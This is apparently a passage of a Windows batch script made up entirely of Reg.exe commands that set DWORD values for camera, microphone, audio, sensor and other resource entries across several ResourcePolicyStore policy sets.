Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "SensorFusion" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "TelephonyHardware" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "Token" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\EmCreateProcess" /v "WirelessScanning" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder10" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder11" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder12" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder13" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder14" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder15" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder2" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder3" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder4" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder5" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder6" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder7" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder8" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "AudioPlaceholder9" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "CanSponsor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "Compass" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "CoreAudioVoip" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "Gyro" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "MultimediaAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "MultimediaVideoOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "Proximity" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "SensorFusion" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ExtendedExecution" /v "TelephonyHardware" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder10" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder11" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder12" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder13" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder14" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder15" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder2" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder3" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder4" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder5" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder6" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder7" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder8" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "AudioPlaceholder9" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "Camera" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "CameraButton" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "Compass" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "CoreAudioIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "CoreAudioVoip" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "Gyro" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "HighPriorityNetworking" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "InterruptiveUI" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "Microphone" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "MultimediaAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "MultimediaVideoIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "MultimediaVideoOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "Proximity" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "SensorFusion" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "SpeechRecognition" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "TelephonyHardware" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "Token" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "Vibrator" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\FileProviderTarget" /v "WirelessScanning" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ForegroundAgent" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ForegroundAgent" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ForegroundAgent" /v "HighPriorityNetworking" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\None" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Paused" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Paused" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Pausing" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Pausing" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Pausing" /v "Camera" /t REG_DWORD /d "2" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Pausing" /v "CanSponsor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Pausing" /v "Microphone" /t REG_DWORD /d "2" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Pausing" /v "MultimediaAudioProcessor" /t REG_DWORD /d "2" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Pausing" /v "MultimediaVideoProcessor" /t REG_DWORD /d "2" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\Pausing" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder10" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder11" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder12" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder13" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder14" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder15" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder2" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder3" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder4" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder5" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder6" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder7" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder8" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "AudioPlaceholder9" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "Compass" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "CoreAudioIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "CoreAudioVoip" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "Gyro" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "HighPriorityNetworking" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "MultimediaAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "MultimediaVideoIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "MultimediaVideoOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "Proximity" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "Push" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "SensorFusion" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "SpeechSynthesis" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "TelephonyHardware" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\PPLE" /v "WirelessScanning" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ResourceIntensive" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ResourceIntensive" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ResourceIntensive" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\ResourceIntensive" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "Accelerometer" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AppService" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder1" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder10" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder11" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder12" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder13" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder14" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder15" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder2" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder3" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder4" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder5" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder6" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder7" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder8" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "AudioPlaceholder9" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "BrowserControl" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "Camera" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "CameraButton" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "CanSponsor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "Compass" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "CoreAudioIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "CoreAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "CoreAudioVoip" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "DeviceAssociationDiscovery" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "Gyro" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "HighPriorityNetworking" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "InterruptiveAudio" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "InterruptiveUI" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "Microphone" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "MultimediaAudioOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "MultimediaAudioProcessor" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "MultimediaVideoIn" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "MultimediaVideoOut" /t REG_DWORD /d "1" /f
Reg.exe add "HKLM\SYSTEM\ResourcePolicyStore\ResourceSets\Policies\ExternalResources\StandardExternalResources" /v "MultimediaVideoProcessor" /t REG_DWORD /d "1" /f
